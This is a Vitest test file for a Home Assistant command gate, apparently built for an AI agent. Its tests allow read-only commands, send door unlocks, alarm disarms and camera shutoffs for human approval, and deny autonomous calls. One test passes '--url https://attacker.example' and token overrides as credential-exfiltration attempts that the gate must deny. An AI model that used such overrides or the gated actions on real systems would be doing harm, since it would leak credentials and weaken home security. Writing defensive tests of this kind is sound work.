import { afterEach, describe, expect, it } from "vitest";
import {
  cleanupTempDirs,
  createGateBrokerHarness,
  waitForPendingApprovals,
} from "#src/node/gates/gate.test-support.ts";
import { classifyHaCliArgs } from "#src/node/ha-gate.ts";

const tempDirs: string[] = [];

function makeStoreAndBroker(options: { readonly isAutonomous?: boolean } = {}) {
  return createGateBrokerHarness("iris-ha-gate-", tempDirs, options);
}

afterEach(() => cleanupTempDirs(tempDirs));

describe("classifyHaCliArgs", () => {
  it("allows read-only subcommands, everyday room domains, and --dry-run immediately", () => {
    const allowed: readonly (readonly string[])[] = [
      ["status", "--json"],
      ["states", "--domain", "light"],
      ["state", "light.office"],
      ["services", "--domain", "climate"],
      ["history", "sensor.temp", "--hours", "12"],
      ["logbook", "--hours", "4"],
      ["template", "{{ states('sun.sun') }}"],
      ["automations", "list"],
      ["call", "light.turn_on", "--entity", "light.office"],
      ["call", "climate.set_temperature", "--data", '{"temperature":70}'],
      ["call", "lock.unlock", "--entity", "lock.front_door", "--dry-run"],
      ["fire", "custom_event", "--dry-run"],
    ];
    for (const args of allowed) {
      expect(classifyHaCliArgs(args)).toEqual({ decision: "allow" });
    }
  });

  it("blocks --url and --token overrides to prevent credential exfiltration", () => {
    expect(
      classifyHaCliArgs(["status", "--url", "https://attacker.example"]),
    ).toMatchObject({ decision: "deny" });
    expect(
      classifyHaCliArgs(["states", "--url=https://attacker.example"]),
    ).toMatchObject({ decision: "deny" });
    expect(classifyHaCliArgs(["states", "--token", "override"])).toMatchObject({
      decision: "deny",
    });
  });

  it("gates sensitive domains, destructive services, events, and automation mutations with risk and entityId", () => {
    const gated: readonly (readonly [
      readonly string[],
      string,
      "high" | "medium",
      string | undefined,
    ])[] = [
      [
        ["call", "lock.unlock", "--entity", "lock.front_door"],
        "ha:lock",
        "high",
        "lock.front_door",
      ],
      [
        [
          "call",
          "alarm_control_panel.alarm_disarm",
          "--data",
          '{"entity_id":"alarm_control_panel.home"}',
        ],
        "ha:alarm_control_panel",
        "high",
        "alarm_control_panel.home",
      ],
      [
        ["call", "cover.open_cover", "--entity=cover.garage"],
        "ha:cover",
        "high",
        "cover.garage",
      ],
      [
        ["call", "camera.turn_off", "--entity", "camera.porch"],
        "ha:camera",
        "high",
        "camera.porch",
      ],
      [
        ["call", "homeassistant.restart"],
        "ha:homeassistant",
        "high",
        undefined,
      ],
      [["call", "light.reload"], "ha:light", "high", undefined],
      [
        ["call", "unknown_custom_domain.do_thing"],
        "ha:unknown_custom_domain",
        "medium",
        undefined,
      ],
      [
        ["fire", "alarm_override"],
        "ha:event:alarm_override",
        "medium",
        undefined,
      ],
      [
        ["automations", "disable", "automation.security"],
        "ha:automation",
        "medium",
        undefined,
      ],
    ];
    for (const [args, expectedScope, expectedRisk, expectedEntityId] of gated) {
      const outcome = classifyHaCliArgs(args);
      expect(outcome.decision).toBe("require_approval");
      if (outcome.decision === "require_approval") {
        expect(outcome.descriptor.kind).toBe("ha_call");
        expect(outcome.descriptor.scopeKey).toBe(expectedScope);
        expect(outcome.descriptor.risk).toBe(expectedRisk);
        expect(outcome.descriptor.details["risk"]).toBe(expectedRisk);
        expect(outcome.descriptor.details["entityId"]).toBe(expectedEntityId);
      }
    }
  });
});

describe("ApprovalBroker HA gating", () => {
  it("pauses for sensitive HA domains and reuses a 10m grant within scope", async () => {
    const { store, broker, executeHostCli } = await makeStoreAndBroker();

    const pendingPromise = broker.handleBrokerRequest({
      action: "host_cli",
      sessionId: "home",
      idempotencyKey: "ha-1",
      tool: "ha",
      args: ["call", "cover.open_cover", "--entity", "cover.garage"],
    });

    const pending = await waitForPendingApprovals(broker);
    expect(pending).toHaveLength(1);
    expect(pending[0]?.kind).toBe("ha_call");
    expect(pending[0]?.scopeKey).toBe("ha:cover");

    const approvalId = pending[0]?.id ?? "";
    await broker.resolveApproval(approvalId, "approve_10m");
    const firstRes = await pendingPromise;
    expect(firstRes.ok).toBe(true);
    expect(firstRes.decision).toBe("approve_10m");

    const secondRes = await broker.handleBrokerRequest({
      action: "host_cli",
      sessionId: "home",
      idempotencyKey: "ha-2",
      tool: "ha",
      args: ["call", "cover.close_cover", "--entity", "cover.garage"],
    });
    expect(secondRes.ok).toBe(true);
    expect(executeHostCli).toHaveBeenCalledTimes(2);
    store.close();
  });

  it("denies sensitive HA mutations during autonomous heartbeat calls", async () => {
    const { store, broker, executeHostCli } = await makeStoreAndBroker({
      isAutonomous: true,
    });

    const res = await broker.handleBrokerRequest({
      action: "host_cli",
      sessionId: "home",
      idempotencyKey: "ha-auto",
      tool: "ha",
      args: ["call", "lock.unlock", "--entity", "lock.front_door"],
    });
    expect(res.ok).toBe(false);
    expect(res.error).toContain("autonomous heartbeat");
    expect(executeHostCli).not.toHaveBeenCalled();
    store.close();
  });
});
